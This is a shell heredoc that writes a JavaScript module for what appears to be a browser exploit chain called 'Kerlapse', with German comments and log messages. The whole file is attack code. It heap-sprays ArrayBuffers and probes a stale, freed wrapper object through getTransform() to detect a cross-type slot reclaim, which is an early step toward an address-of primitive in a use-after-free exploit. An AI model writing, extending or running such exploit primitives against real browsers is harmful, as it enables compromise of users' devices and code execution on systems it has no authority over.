cat << 'EOF' > /mnt/kerlapse/js/addrof.js
window.KerlapseAddrof = {
    leak: async function(staleWrapper) {
        window.addLog('info', '[Addrof] Versuche Cross-Type Leak (ArrayBuffer)...');
        let abs = [];
        // Wir sprayn ArrayBuffers mit einer spezifischen Größe (768 Bytes)
        for (let i = 0; i < 500; i++) {
            let ab = new ArrayBuffer(768);
            let dv = new Float64Array(ab);
            for (let j = 0; j < dv.length; j++) {
                dv[j] = 1337.1337 + i + (j * 0.001);
            }
            abs.push(ab);
        }

        try {
            let m = staleWrapper.getTransform();
            window.addLog('info', '[Addrof] Matrix: a=' + m.a + ' b=' + m.b);
            if (Math.abs(m.a - 1337.1337) < 0.1) {
                window.addLog('info', '[Addrof] JACKPOT! ArrayBuffer hat den Slot übernommen.');
                return true;
            }
        } catch(e) {
            window.addLog('error', '[Addrof] getTransform threw: ' + e);
        }
        window.addLog('warn', '[Addrof] Kein Cross-Type Reclaim. Heap-Geometrie stimmt noch nicht.');
        return false;
    }
};
EOF
